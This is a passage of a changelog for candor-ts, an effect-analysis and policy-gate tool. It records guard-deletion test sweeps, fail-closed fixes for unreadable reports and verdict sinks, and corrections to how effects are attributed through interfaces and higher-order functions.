  — the `toString` is correctly minted as its own unit (no longer folded into whatever textually
  contained it) but nothing ever edged to it, so both the coercing function and `<module>` vanished from
  `functions[]` PURE. Fixed by mirroring the general interface-CHA dispatch site's own shape check
  (`cls.members ?? cls.properties ?? []`) rather than inventing a second rule.
  A third, related gap found auditing every consumer of `interfaceImpls` (not part of either regression
  report, but the same class): the `CANDOR_WORKSPACE_CHAIN` prototype's union emitter keyed implementors
  by `c.name?.text`, silently dropping any structural implementor (no `.name` at all) from the list its
  effects are unioned over — a pure named implementor beside an effectful structural one could publish
  the union as "pure across all impls," and an interface implemented ONLY structurally could skip the
  union entirely before its own `CHA_FANOUT_LIMIT` widening was ever reached. Fixed by tracking whether
  any implementor was dropped and forcing the same honest-Unknown widening the fan-out limit already
  applies — never a narrower claim than the evidence supports. Gated behind the opt-in env var; default
  scans are unaffected by construction.
  Over-charge controls, both directions: a PROVEN identity wrapper (`return x;`) over a genuinely pure
  implementor resolves fully pure (no fabricated effect, no blanket Unknown hedge) and over a genuinely
  effectful one still resolves the real effect, not a hedge; a structural implementor with a genuinely
  pure `toString` gains nothing. Re-run against hono and zod WITH `node_modules` installed (the stronger
  test — the original A/B ran with dependencies absent, which forces most external dispatch to Unknown):
  BYTE-IDENTICAL to the unfixed HEAD's reports, and axios likewise — the +19/+8 real-corpus value from
  the fix above is preserved unchanged.

## [0.34.0] — 2026-08-31

- **UPGRADING FROM 0.33.1 — re-baselining is not review.** ⟨0.34⟩ is NON-ADDITIVE and this wave
  corrects the classifier in BOTH directions. After regenerating a baseline, **diff it against the
  old one**: effects this release REMOVES will never trip any gate, because `gains` and the baseline
  guard alarm only on effects appearing. A scoped `deny` that went quiet needs eyes, not a re-run.
  Full note, with the measured per-engine numbers and the loud-vs-quiet split, is in the
  [umbrella changelog](https://github.com/tombaldwin/candor/blob/main/CHANGELOG.md).

- **⟨0.33⟩ era markers on permanent prior-floor literals.** `release-preflight [2]` hunts the prior
  floor to catch a bump-miss, and a rung's own ladder comparisons (`spec_predates(spec, "0.33")`)
  reference 0.33 FOREVER by design — so [2] could never go green by fixing anything. Those sites now
  carry a `⟨0.33⟩` marker saying the literal is the RUNG this code names, not a version that bumps.
  Comment-only; no behaviour change.


- **Guard-deletion sweep, round 2 — `query.mjs`, `query-core.mjs`, `mcp.mjs`, `lsp.mjs` (24 guards
  deleted and run to a verdict; 9 unprotected, 1 of them a live defect).** Method unchanged from the
  previous entry (delete/neuter one guard in a throwaway tree, run the FULL battery, and treat a green
  suite as a lead rather than a conclusion — every green was then reproduced by hand against a pre-fix
  build before anything was written).

  **One live defect, not merely an untested guard:**
  - ⚠ **The ⟨0.32⟩ refusal marker was invisible to §3.3.1's direct-file locator, and its guard had never
    executed once.** `refusalMarkerFor`'s directory-scanning branch was gated on `prefix.endsWith(".json")`
    — a condition its only caller makes impossible, because `locatorToPrefix` strips the trailing `.json`
    before `requireReport` ever runs. Deleting the branch left the suite green because there was nothing
    to delete. MEASURED at HEAD, with `rep.refused.json` beside `rep.<crate>.scan.json` (the multi-report
    layout the marker carries its own `prefix` FOR, per scan.mjs's `writeRefusalMarker`):
    `where Net --report <dir>/rep` exits 2 naming the refusal, and `where Net --report
    <dir>/rep.<crate>.scan.json` — the same bytes, the other spelling §3.3.1 accepts — exited **0 with a
    clean answer**. A consumer handed the file path certified reports the most recent scan had refused.
    Fixed by looking the marker up unconditionally in the report's directory when the
    `<prefix>.refused.json` name misses, matching on a DOT-SEGMENT boundary rather than the old branch's
    bare `startsWith` (which would have let a `report` marker cover an unrelated `report-old` beside it —
    an over-refusal invented by the repair, so it has its own control row). Grepping every test file for
    `refused.json` / `refusalMarker` / the operator sentence returned ZERO rows beforehand: the rung's
    READ half was untested here in its entirety, not only in the branch that was broken.

  **Eight guards that work and nothing was testing (all now RED on the exact deletion):**
  - **`writeSinkAtomic`'s `nlink > 1` in-place write** — the OTHER half of the same `resolveSinkArtifact`
    paragraph the previous round fixed the symlink half of (attack A.2, one round apart). With the branch
    neutered, temp+rename gives `--gate-json`'s path a fresh inode and the other name for that file keeps
    the previous run's `{"ok": true}` while the gate fires exit 1.
  - **The duplicate-`--gate-json` refusal** — flagged-but-not-closed by the previous entry, now closed.
    Neutered, the run exits 1, writes the firing verdict to the LAST sink only, and leaves the first
    holding yesterday's green with no way for its reader to tell it lost. Plus the control the dedupe
    needs: the SAME path named twice is one sink, not a refusal.
  - **A flag-shaped `--gate-json` value.** Its own comment claims the check stops a "GATELESS-GREEN"; that
    shape did **not** reproduce (the trailing path becomes an unexpected positional and the run still
    exits 2). What did, three times: `--gate-json --json` / `--text` / `--policy` swallows the flag as a
    FILENAME and creates a file literally named `--json` in the CWD holding the verdict, while the machine
    output the operator asked for is silently dropped. Written up as measured, not as the comment claims.
  - **`confinedPolicyRead`'s `--root` arm (`mcp.mjs`).** Every existing confinement row drives the
    REPO-ROOT arm; the workspace arm decided nothing anywhere. It is the arm the repo-root one structurally
    cannot cover: `policyRoot()` is derived from the CLIENT-CHOSEN `report`, so a `.candor/config`
    discovered ABOVE `--root` widens the repo root past the served workspace. Deleted, `candor_gate` reads
    a policy outside the workspace and echoes its parsed rule text back in `violations[].detail` — the
    arbitrary-file-read channel mcp.mjs's own header names. Its diagnostic is also now its own sentence:
    the shared one named a directory the path IS inside, a refusal whose stated reason its own evidence
    contradicts.
  - **`resolvePrefix`'s `Q.hasReport` existence check (`mcp.mjs`).** Deleted, `candor_where` over a prefix
    naming no report answers `{"directly":[],"inherited":[]}` at `isError: false` — a typo'd `report`
    argument becoming a clean bill of health on the surface an agent trusts most. Two fixtures, because
    the guard's own comment names the second as why it uses `Q.hasReport` and not `existsSync`: a prefix
    whose only siblings are `.callgraph.json` / `.calibrated.json` / `.encountered-*`.
  - **`reportUnread`'s `e.peeked !== true` and `reportOutOfScope`'s present-but-not-a-list arm
    (`query-core.mjs`).** The ADVISORY readers, deliberately lenient where `loadGateReport` is strict —
    and both guards exist to keep that leniency on the pessimistic side. Weakened to `!e.peeked`, a
    `"peeked": "no"` (TRUTHY in this language, as the reader's own comment says) turns
    `unverified --strict`'s `{unverified:[], incomplete:true, unread:["dep-foo"]}` exit 2 into
    `{"ok":true,"unverified":[]}` exit 0 — over bytes `gate --report` refuses. Same inversion of the
    ⟨0.24⟩ advisory-never-more-certain-than-the-gate relation for a non-list `outOfScope`.
  - **`loadGateReport`'s `outOfScope` ELEMENT shape and its `scannedUnder` shape (`query-core.mjs`).**
    A.2 again: the strict-read block above them pins all three arms of `excluded`, the key the ⟨0.32⟩ bug
    report was about, and nothing reached the two siblings in the same loop applying the identical rule.
    Neutered, `{"outOfScope":[{"fn":"dep.sendsNet"}]}` and `{"scannedUnder":"deny Net"}` each turn a
    refusal into `{"ok": true, "violations": []}` at exit 0.

  **Judged, not written up as gaps.** `mcp.mjs`'s `loadReportLoud` carried a `partialIsFatal` option whose
  comment said "`candor_gate` passes it" — **no caller ever did**; `candor_gate` reaches the same rule
  through its own `g.hardFail` throw off `Q.loadGateReport`. A dead knob documented as load-bearing;
  removed, with the comment rewritten to point at where the rule actually lives (behaviour byte-identical,
  verified by hand on a half-corrupt multi-report prefix). And `gate --report`'s
  `gunread = gpol.deny.length ? g.unread : []` carve-out is UNOBSERVABLE on this route: every zero-deny
  policy (`allow`/`forbid`/`only`, or none at all) refuses before the incompleteness arm can matter —
  measured byte-identical on all three, so a row asserting it would assert nothing. Dead weight, like the
  redundant single-sink block the previous round found, not a hole.

  **Honest denominator: 24 guards deleted and run to a verdict this pass**, on top of the previous round's
  2. The exit-code precedence chain — the previous entry's own hand-off — was guard-deleted this time and
  is well covered: `g.hardFail`, the zero-rule refusal, the `gunevaluated` refusal, `loadReportOrDie`,
  lsp's `hardFailDetail`, lsp's `wholePolicyUnanswerable`, `normFns`' per-entry corrupt keys and the
  `excluded` strict read all went RED. **NOT reached: `policy.mjs` entirely, `scan.mjs` (~66 of its ~75
  candidates still stand from the previous round), `lsp.mjs` beyond two guards, `watch.mjs`, `verify*.mjs`,
  and roughly 55 remaining `query.mjs` candidates.** The refusal-marker defect was not translated to the
  other three engines (attack F) — candor-ts is this agent's only repo; the question to ask them is *"does
  your refusal-marker lookup see §3.3.1's direct-file locator for a MULTI-report prefix?"*.
  Verified with the full `npm test` battery (1702 + 204 + 117 + 16 rows, probe and fuzzer), `ci/self-gate.sh`
  and `npm run test:transitive-recall` green at HEAD; every new assertion confirmed RED on its exact
  deletion in a throwaway tree, one mutation live at a time.

- **Guard-deletion sweep of `query.mjs` — sink-collision guards (2 of ~80 candidates examined, both
  unprotected).** Continuing the previous sweep's own hand-off ("`query.mjs`'s ~80 are untouched"),
  scoped by the brief to exit-code precedence first, then sink-collision, then policy parsing.
  Read the whole exit-code precedence chain in the `gate` case closely (⟨0.24⟩ violation-dominates-
  refusal, ⟨0.30⟩/⟨0.32⟩/⟨0.33⟩'s incompleteness causes) and found it heavily guarded by EXISTING tests —
  hardFail-dominates-a-firing-rule, a certain violation dominating a whole-policy refusal (both on the
  exit code and in the document), and an in-scope violation dominating the `unread`-class cause all have
  dedicated rows already. Did not guard-delete any node of that chain directly (see report); it is the
  most examined part of this file and the most likely reason the two real gaps below turned up in
  sink-collision instead.
  `resolveGateReportVerb`'s `--gate-json` sink-collision machinery has TWO independent implementations of
  every check: a single-value block keyed on `preScanGateArgs`'s last-seen `--gate-json`, then a
  `namedSinks` loop that repeats every check (plus `CANDOR_CONFIG`, which the single-value block omits
  entirely) for every distinct `--gate-json` in argv, including the sole one. Two guards examined:
  - **`refuseGateJsonAtConfig` (`.candor/config` is never a verdict sink) had ZERO test coverage on
    EITHER of its two call sites, and zero on scan.mjs's separate, identically-named copy either** —
    grepping the whole suite for its message found nothing anywhere. Neutering both call sites left the
    full 1666-row suite green; a manual repro then had `gate --gate-json <dir>/.candor/config` overwrite
    the file that configures the run, at EXIT 1 (a "successful" gate reporting its violation over the
    wreckage). Closed with a new `test.mjs` block: the refusal fires (exit 2, config byte-identical), plus
    a negative control that the same report/policy sunk at an ordinary path still gates for real. Confirmed
    RED on deleting both call sites and GREEN at HEAD.
  - **`resolveSinkArtifact`'s symlink-following (the ⟨0.28⟩ "a symlinked sidecar is left alone" ruling)
    has a test for scan.mjs's report/sidecar writes but none for query.mjs's OWN, separate `--gate-json`
    sink** — this file's own comment says the two engines don't share this code ("must not import from
    this file"), and the fix for one route's symlink handling was never asked of its sibling (the A.2
    pattern). Neutering `resolveSinkArtifact` to `return p` (skip the symlink-follow loop) left the suite
    green; a manual repro then had `fs.renameSync` replace a `--gate-json` SYMLINK with a regular file
    holding the new verdict, stranding the canonical shared target it pointed at with yesterday's stale
    content. Closed with a new `test.mjs` block asserting the link survives as a link and the canonical
    target (not the link path) carries the new verdict. Confirmed RED (2 of 3 new assertions fail) on the
    deletion and GREEN at HEAD.
  Judged, not written up as gaps: the single-value collision-check block (`--policy`/`--report`/expanded-
  report-files/`CANDOR_POLICY`/config-declared-policy, ~6 call sites) is provably redundant with the
  `namedSinks` loop that runs immediately after it — neutering all six calls (keeping the `expandedInputs`
  computation the loop needs) left the full suite green AND left every hand-reproduced collision
  (`--policy`, `--report`, `CANDOR_POLICY`) still refused, byte-for-byte the same message, because the
  loop performs a strict superset of the same checks for every named sink including the sole one. Not
  fixed or tested further — it is dead-weight defense-in-depth, not a gap, and deleting the redundant
  block is a simplification left for a cleanup pass, not this one.
  Also spot-checked, not guard-deleted (see report for the reasoning): `resolveGateReportVerb`'s "given
  more than once" duplicate-`--gate-json` refusal appears to have no dedicated test on the `query.mjs`
  route either (only scan.mjs's `--out`/`--gate-json` duplicate rows exist) — flagged, not closed.
  **Honest denominator: 2 of ~80 query.mjs candidates guard-deleted and run to a verdict; both were
  unprotected and are now fixed. The exit-code precedence chain (this sweep's first priority) was read in
  full but not itself guard-deleted; policy parsing is untouched. ~78 of ~80 remain for the next pass,
  starting with the precedence chain's own line-by-line deletion and the flagged duplicate-sink row.**
  All rows verified with the full suite (`test.mjs --parallel`, `test-mcp.mjs`, `test-lsp.mjs`,
  `node --test test-unit.mjs`) green at HEAD; each fix's regression assertions confirmed RED on the exact
  deletion in a throwaway worktree, reverted before the next candidate so no two mutations were ever live
  at once.

- **Guard-deletion sweep of `scan.mjs`'s silent-vs-disclosed boundary — masking, dispatch-fanout, and
  dep-chain-join guards.** Continuing `bin/AGENT-CORPUS-BRIEF.md`'s attack C (delete each guard, see if
  anything notices): 9 candidates in the four named categories (masking guards, dispatch-fanout bounds,
  alias truncation, dep-chain joins), out of ~75 enumerated for this file — `query.mjs`'s ~80 remain
  entirely unexamined. 6 of the 9 are well-protected (1–4 assertions red on deletion, confirmed by direct
  removal and a full `test.mjs --parallel` re-run each time): the alias-truncation fail-closed bound
  (`ALIAS_HOPS`), the published-`.d.ts` union emitter's own fan-out bound and its `truncated`/census-cap
  guards (three separate lines), and the Exec/Fs masking guards (a runtime program head / runtime path
  leaves the surface `incomplete`). Two were not:
  - **The IN-SCAN interface-dispatch fan-out bound had zero coverage**, unlike its twin at the published-
    typings union emitter (which has fixtures at both edges of the bound already). Deleting `&&
    impls.length <= CHA_FANOUT_LIMIT` from the in-scan guard (the `store.save()`-through-a-parameter
    resolution) left the FULL 1657-assertion suite green: a caller through a 13-implementer interface
    silently inherited the union of all 13 bodies' effects (Fs included) instead of failing closed to
    `Unknown[dispatch:…]` — the identical fabrication vector the union side's own fixtures already guard,
    one call site over (rxjs's real `Operator` interface has 70 implementers). Closed with a new
    `test.mjs` block mirroring the union side's own "at the bound / past the bound / past the bound with
    all-pure implementers" trio, plus both gate directions. Confirmed RED on the exact deletion (2 of the
    4 new assertions fail) and GREEN at HEAD.
  - **The Db masking guard's own documented purpose — a benign SIBLING call masking an invisible one in
    the SAME function — had zero coverage.** The existing `⟨0.29⟩` fixture for this guard's neighbourhod
    (the params-position fix) uses a function with ONE Db call that captures no table at all, which fires
    AS-EFF-008 through policy.mjs's OTHER disjunct (`reached.length === 0`) regardless of whether this
    guard's `incomplete` flag is set — so it never actually exercised the guard being tested. Reproduced
    directly: a function with two `db.query(...)` calls, one literal (captures `ok_table`) and one fully
    runtime, under `allow Db ok_table` — deleting the guard changed the scan-time gate's own exit code
    from 1 (AS-EFF-008, correctly refusing to certify) to 0 (`policy ✓`, a false certification of a
    function that also runs an arbitrary query). Closed with a new `test.mjs` fixture asserting the
    over-charge control (the benign table is still captured) alongside the fail-closed one (the sibling
    call still marks the surface incomplete, and the gate still refuses). Confirmed RED on the exact
    deletion and GREEN at HEAD.
  Also investigated and downgraded from suspected defect to non-issue: the dep-chain join's `netClass
  unknown-host -> cell.netIncomplete` line (scan.mjs) also showed a fully green suite on deletion, but a
  direct reproduction (a producer publishing a masked/hostless Net surface, chained via `CANDOR_DEPS`)
  showed the consumer's `netClass`/`incomplete` output BYTE-IDENTICAL with the line deleted — it is
  redundant with the separate `cell.incomplete` set join two lines above it (which already carries `"Net"`
  from the producer's own `entry.incomplete`), not a silent gap. Filed as a possible dead-code
  simplification, not a soundness finding — out of scope for this sweep to act on further.
  All three new/confirmed-covered candidates verified with `test.mjs --parallel` (full suite, both before
  the addition — at pre-fix baseline — and after); the two closed gaps each add assertions that are RED on
  the specific line's deletion and GREEN at HEAD, verified by direct removal in the working tree (not by
  reasoning) and reverted via `git checkout` between candidates so no two mutations were ever live at once.
  **Honest denominator: 9 of ~75 scan.mjs candidates in the four named categories; `query.mjs`'s ~80 are
  untouched.** The remaining scan.mjs candidates in these categories, and all of query.mjs (exit-code
  precedence, sink-collision, policy parsing), are unexamined and should be the next pass's starting point.

- **LSP fail-open closed: a corrupt/unreadable report degraded to "clean file, no squiggles" in the
  editor.** A guard sweep found `lsp.mjs`'s `diagnosticsFor`, `hoverAt` and `codeLenses` calling
  `Q.loadReport` directly, with none of the `hardFail` handling the CLI's `loadReportOrDie` (exit 2)
  and the MCP `loadReportLoud` (throw) both apply. Reproduced: a `.candor/report.json` with garbage
  bytes, or `chmod 000`, over a real scanned project with `deny Net` — `Q.loadReport` returns `[]`
  tagged `hardFail`, and pre-fix, all three surfaces read the empty array as "no effects": diagnostics
  published `[]` (no AS-EFF-006 squiggle for a function that genuinely performs Net), codeLens answered
  `[]`, hover answered `null`. A second shape is quieter still: a multi-report (Rust/workspace-form)
  prefix with ONE corrupt sibling among healthy ones got NO disclosure of any kind, not even the
  existing (quiet) `reportJudgedNothing` logMessage — that predicate ANDs `analyzed.count<=0` across
  every sibling, so one healthy sibling with real entries makes it return `false` and the corrupt
  sibling's absence is never named.
  Checked intent first, per the family rule (an audit that assumes either direction is a guess): `git
  log` on the three functions turns up zero mentions of `hardFail`/corrupt-report handling, and the
  prior "five routes, not four" rung (`4bcbcb8`) already establishes that this file's silence on a
  report-quality cause is a bug pattern, not a design choice — it fixed the identical shape for the
  ⟨0.21⟩/⟨0.30⟩/⟨0.32⟩ scope causes and left `hardFail` as the one cause `reportCompleteness` does not
  carry. No comment or SPEC clause argues for fail-open here; the absence of a justification is itself
  the finding.
  Ruling: fail-open was not intentional, and the middle path applies — never crash the session (LSP has
  no exit code and killing the connection would cost every OTHER open file for a fault a re-scan clears
  in seconds), but never let "the engine declined to answer" render as "the engine answered clean"
  either. Implemented with the CLI/MCP FULL-vs-PARTIAL split carried onto the editor's two kinds of
  surface: `diagnosticsFor` (the live GATE — squiggles ARE its whole verdict) takes the strict
  `candor_gate`/`partialIsFatal:true` bar on EITHER kind of `hardFail` and refuses to draw any ordinary
  squiggle, publishing a `report-unreadable` diagnostic at line 0 of every open document instead (there
  is no "innocent file" to misattribute it to, unlike the ⟨0.30⟩/⟨0.32⟩ scope causes: a report that
  cannot be read says nothing about ANY function in ANY document). `hoverAt`/`codeLenses` are read-only
  per-function surfaces (the LSP analogue of `Q.show`/`Q.map`), so they keep MCP's looser bar: only a
  FULL failure (every report file at the prefix unreadable) gets a visible marker in place of the
  answer (hover text / a single lens); a PARTIAL failure (some siblings loaded) still answers from
  whatever loaded, matching the read-only MCP tools' own tolerance. All three call `warnLoudOnce`
  (window/logMessage + window/showMessage) once per cause, mirroring the two-channel rule ⟨0.32⟩'s rung
  already uses for a gate that cannot be green.
  Controls: over-charge control — a healthy report's full LSP output (diagnostics + codeLens + 2×
  hover) is byte-identical before and after, verified by diffing the pre-fix and post-fix servers over
  the same fixture. 15 new `test-lsp.mjs` rows (FULL via malformed JSON, FULL via `chmod 000`, PARTIAL
  via a corrupt multi-report sibling, and the healthy CONTROL), all RED on revert of `lsp.mjs` alone
  and GREEN at HEAD. `npm run lint`, `test-unit.mjs` (129), `test.mjs --parallel` (1657, 8 shards),
  `test-mcp.mjs` (198), `test-lsp.mjs` (117, +15), `test-watch.mjs` (16), `fabrication_probe.mjs`,
  `fuzz.mjs` (25 seeds) and `ci/self-gate.sh` all green individually.

- **Guard-deletion sweep of `mustHedge` (query-core.mjs) — two of its seven OR-clauses were unprotected.**
  `bin/AGENT-CORPUS-BRIEF.md`'s "attack C" (delete each guard, see if anything notices) run against
  `mustHedge`'s `c.unanalyzed?.length || c.judgedNothing?.length || c.noManifest?.length ||
  c.unreadable?.length || c.outOfScope?.length || c.unread?.length || c.unaskedRules?.length` chain —
  the single chokepoint `where`/`map`/`show`/`blindspots`/`reachable`/`containment`/`tour`/`diff`/`gains`
  and MCP's `withCompleteness`/`nestWithCaveat` all read to decide whether an answer needs the
  `incomplete` caveat. Five arms (`unanalyzed`, `judgedNothing`, `noManifest`, `unreadable`, `unread`)
  are well covered (1–31 assertions go red on deletion, confirmed by direct removal in a throwaway
  worktree and full re-runs of `test.mjs`/`test-mcp.mjs`/`test-lsp.mjs`). Two were not:
  - `outOfScope`: deleting `|| c.outOfScope?.length` left `test.mjs` (1649 assertions), `test-mcp.mjs`
    (198) and `test-lsp.mjs` (103) entirely green. No existing fixture constructs a report carrying
    `outOfScope` alone (no `unanalyzed`/`unread`/`judgedNothing` riding along) and checks that the
    plain descriptive verbs still hedge over it — every prior `outOfScope` row exercises either the
    scan's own emission (`gate --report`, `fix-gate`/`unverified --strict`) or a route that reads the
    key directly through `advisoryAnswer`, never through `mustHedge`. Closed with a new end-to-end
    block in `test.mjs` (a single synthetic report, seven verbs) — confirmed RED on the same deletion,
    GREEN at HEAD.
  - `unaskedRules`: not merely untested but **unreachable from any current call site**. Every caller
    that computes `reportCompleteness(prefix, denyRules)` with a non-empty `denyRules`
    (`whatif`/`fix-gate`/`unverified`, the only three) reads `wcomp.unaskedRules`/`fgComp.unaskedRules`/
    `uComp.unaskedRules` directly into `advisoryAnswer`'s own parameter — never through `mustHedge` on
    that same object — so this arm is presently dead code (confirmed: deleting it changes nothing in
    `test.mjs`/`test-mcp.mjs`/`test-lsp.mjs`; my first pass had wrongly recorded 40+ failures here, a
    false RED traced to a concurrent `pkill -f "scan.mjs"` from an unrelated agent killing this suite's
    own spawned child scans mid-run — re-run twice clean after the interference, see `bin/
    AGENT-CORPUS-BRIEF.md` rule 12 on verifying a measurement rather than trusting the first pass). Not
    wired into any verb (that would be a gate-semantics change beyond this sweep's scope) — instead
    pinned at the function level: a new `test-unit.mjs` row calls `mustHedge` directly with each of the
    seven arms in turn, non-empty and empty, so a future policy-aware descriptive verb that finally
    routes through `mustHedge` inherits protection instead of being the eighth silently-untested arm.
    Both new tests prove RED on deletion (verified by direct removal, not by reasoning) and GREEN at
    HEAD; all seven existing suites (`lint`, `test-unit`, `test.mjs --parallel`, `test-mcp`, `test-lsp`,
    `test-watch`, `fabrication_probe`, `fuzz`, `ci/self-gate.sh`) stay green with the additions, and
    `test.mjs`'s runtime is unaffected (8 new fast assertions on an existing fixture).
  Also spot-checked and found **well-protected** (no fix needed): `scan-core.mjs`'s
  `nodeCoreUnreviewed` fail-closed floor (flipping its default from `Unknown[native:…]` to
  reviewed-pure — 10 assertions red) and `netClassesOf`'s `unknown-host` fallback (deleting the
  masked/hostless carve-out — 7 assertions red).

- **Test coverage gap closed: `7a12017`'s MCP confinement-root fix had a fixture that could not
  discriminate it from its own absence.** A revert sweep (2026-08-29, `bin/AGENT-CORPUS-BRIEF.md`
  rule A) found that of `7a12017`'s two defects, only item 1 (`candor_whatif` no-policy silent-eval)
  was actually protected — reverting item 2 (the confinement root for an explicit caller-supplied
  `policy` path: `policyRoot()`, which prefers a `.candor/config`-discovered repo root, else the
  parent of a `.candor/` report directory, else the report's own directory, over the old always-
  `dirname(prefix)` default) left `test-mcp.mjs` green. Cause: the existing regression row
  (`wi(2)`/`wi(3)`, "a repo-root policy is READ…") puts its report prefix directly in the fixture
  workspace `W`, which also has a checked-in `.candor/config` — so the OLD root (`dirname(prefix)`)
  and the NEW root (`.candor/config`'s discovered `repoRoot`) resolve to the *same* directory, and the
  row is true under both the fixed and the reverted code. Severity: this bug fails CLOSED (a
  legitimate repo-root policy is refused, not a violation waved through), so it is the safe
  over-report direction, not a cardinal sin — but it was still unprotected for seven weeks.
  Added a discriminating fixture: a report living INSIDE `.candor/` with NO checked-in
  `.candor/config`, gated by an explicit policy at the repo root (a sibling of `.candor/`, outside
  it) — a shape where the OLD root (`.candor/` itself) and the NEW root (its parent) are genuinely
  different directories. Confirmed RED on a revert of item 2 alone (isolated from item 1's fix) and
  GREEN at HEAD. Renamed/annotated the original non-discriminating row rather than deleting it — it
  still exercises a true, real behaviour (a checked-in-config-derived root is read, fail-closed on a
  missing path, refused outside the repo), just not the specific root-selection bug its old name
  implied it covered.
  Also found, incidentally: a LATER, unrelated fixture (`4faac08`'s `.candor/config`-alias-resolution
  test for `candor_gate`) happens to share the exact `.candor/`-nested-report / repo-root-policy shape
  and DOES fail on the same revert — so the full `test-mcp.mjs` suite was not actually blind to this
  regression at current HEAD, only the specific row named for it was. Both facts are true at once:
  the suite-level claim "reverting item 2 leaves the suite green" does not hold at HEAD (a real
  fixture written for a different feature 19 days later already catches it by accident), while the
  narrower claim "the row that documents this fix cannot tell it from its absence" does hold and is
  the one worth fixing, since relying on an unrelated fixture's incidental coverage is not durable.
  `npm test`'s `&&`-chained stages (`test-lsp.mjs`, `test-watch.mjs`, `fuzz.mjs`) were reported as
  masked by a pre-existing `test.mjs` failure (`--agents prints the version header…`) on the three
  most recent ts commits at the time of that sweep; investigated here and NOT reproducible at HEAD
  (`d5f6c0c`) or at its two most recent ancestors (`8584572`, `0e1f05f`) — a full `npm test` run
  completes end to end, and the isolated `--agents` header/doc-match check passes for both
  `scan.mjs` and `query.mjs` at all three SHAs.

- ⚠ **FABRICATION, closed: a shared higher-order function's effects were charged to EVERY caller,
  not just the one whose callback actually performed them.** BACKLOG "FABRICATION in ts and swift: a
  shared HOF's effects are charged to EVERY caller", reproduced against all four real engines: a `hof`
  called from two sites with two different named callbacks (`callerA` passing an `Fs`-performing
  `sinkA`, `callerB` passing a pure `sinkB`) read `callerA=[Fs] callerB=[Fs]` — candor-java is
  call-site precise (`[Fs,Unknown]`/`[Unknown]`), candor-rust falls back to the honest `Unknown`/
  `Unknown`; candor-ts (and candor-swift, tracked separately) unioned every effect ever reached
  through the shared HOF and handed the whole union to every caller. This is the safe (over-report)
  direction, not a cardinal sin in the strict sense, but it is a real false positive: `deny Fs
  callerB` failed on a function that performs no I/O.
  Mechanism: `scan.mjs`'s callback-flow pass (`callbackArgs`/`paramInvokes`, "the callback_named
  move") pooled what EVERY call site passed to a parameter-invoking function into one shared bucket
  keyed only by the callee's name, then attributed the pooled result to the HOF's own record — which
  every caller inherits identically through the ordinary call-graph edge. Two callers passing
  different named callbacks could therefore never be told apart.
  Fixed by keeping the callback-flow record PER CALL SITE (each entry now carries the calling
  function's own record, not just a target/opaque flag pooled by index). Pass 2b now distinguishes:
  UNIFORM (every call site agrees, or there is only one — attributed to the HOF's own record exactly
  as before, so the common single-caller/single-target shape is report-byte-identical) from DIVERGENT
  (call sites disagree — two different named callbacks, or a mix of named and unresolvable ones): the
  HOF's shared record is left untouched (it has no single caller-independent truth), and each calling
  function is edged directly to what IT resolved at ITS OWN call site. A call site whose callback
  genuinely cannot be resolved (a parameter, a dynamically chosen function, a value from a collection)
  still surfaces `Unknown` — on that caller alone, never silently pure and never borrowed from, or
  lent to, a sibling call site (a fabrication-fix that goes silent is measured as far worse than the
  bug it closes; this one does not).
  Chose the "clean" per-call-site attribution (Fs only where resolvable, Unknown only where not) over
  candor-java's own hedge (`effect+Unknown`): candor-ts already resolves the common built-in-HOF case
  (`arr.forEach(namedFn)`) this way with no hedge, and the DIVERGENT branch above is now consistent
  with it rather than introducing a second convention for user-defined HOFs.
  Falsified against the pre-fix binary: `callerB` read `[Fs]` before, is omitted (pure) after;
  `callerA` reads `[Fs]` both before and after (the under-report guard — the real violation survives);
  a third caller passing a genuinely dynamic callback reads `Unknown` both before and after, never
  pure. `fabrication_probe.mjs` did not catch this — it is scoped to whole-module κ-table
  over-painting on node builtins (`net`/`http`/`fs` member-level pure-vs-effectful splits), a
  different mechanism from this callback-flow pass, and exercises no user-defined multi-caller HOF
  shape. Regression-checked on two real npm packages with heavy internal HOF use (lodash, ramda):
  zero functions lost a real effect, zero gained one, zero silently went pure; lodash's own source
  contains a live instance of exactly this shape (`_getAllKeys`/`_getAllKeysIn` both call the shared
  `_baseGetAllKeys` with different named `keysFunc` arguments) and now resolves each caller to its own
  target instead of pooling both onto `_baseGetAllKeys`'s shared record. `node test.mjs --parallel`:
  1649 passed, 0 failed (was 1643).

- ⚠ **CARDINAL SIN, closed: a peek finding was scope-matched against the WRONG ENTITY.** BACKLOG
  "FOUR-WAY CARDINAL SIN — a peek finding is scope-matched against the WRONG ENTITY", the ts entry
  (candor-swift `7378f4f` closed the same class for itself first, for a harder reason — see below). The
  peek's synthetic tsconfig lists ONLY the excluded files as roots, with no in-scope context at all, so a
  finding is always named — and SCOPE-TESTED — against the EXCLUDED DECLARATION's own qualified name. A
  policy scoped to the IN-SCOPE CALLER (`deny Net Runner`) can therefore never match, however denied the
  effect. MEASURED, pre-fix: an in-scope `RunnerMain` dispatching (via a factory returning the shared
  `Doer` interface) into an excluded `class EvilDoer implements Doer` performing `fetch(...)` answered
  `deny Net Runner` at exit 0, `outOfScope: []` — while the identical tree under the UNSCOPED `deny Net`
  already named `EvilDoer.work` directly. Reproduced IDENTICALLY on a PURE-STRUCTURAL conformer (an object
  literal typed `: Doer`, no `implements` clause at all): the dispatch MECHANISM turned out irrelevant,
  because the peek child never attempts dispatch resolution against in-scope code in the first place — it
  infers an effect on a function in total isolation, and the parent tested scope against that function's
  own name and nothing else.
  Fixed by teaching the peek's own excluded-file re-parse a cheap, syntax-level `satisfies` annotation:
  does this declaration's `implements X` / `: X` name an interface, and if the checker (which sees the
  WHOLE type graph reachable from the excluded file's own imports, in-scope or not, regardless of which
  files were named as this run's ROOTS) resolves `X` to a declaration OUTSIDE this run's own file set, name
  it project-relative (a new internal `--peek-root` flag carries the real project root down to the child).
  The PARENT then correlates that interface against ones its OWN primary analysis already knows are
  dispatched into from in-scope code — `localIfaceDispatchCallers`, recorded AT THE CHA RESOLUTION SITE
  itself (not reconstructed from the flat callgraph afterward, which cannot distinguish a genuine interface
  dispatch from a caller that merely also happens to call one implementer directly by concrete type — a
  real false-positive shape this design specifically avoids), plus the existing `dispatch:<Iface>.<member>`
  honesty disclosure (⟨0.6⟩) for the case CHA could not resolve at all (an object-literal conformer, or a
  fan-out over `CHA_FANOUT_LIMIT`). A scoped deny rule now fires on a peek finding if EITHER the excluded
  declaration's own name matches, OR any of those caller names does — attribution is UNCHANGED (still the
  excluded declaration; ts never loses track of which one, unlike candor-swift's harder multi-file case),
  only the scope TEST widened. One `evaluatePolicy` call per finding (never batched across findings sharing
  a caller candidate), so two different excluded declarations that happen to share a dispatch-through
  caller cannot bleed each other's effects into a shared aggregate.
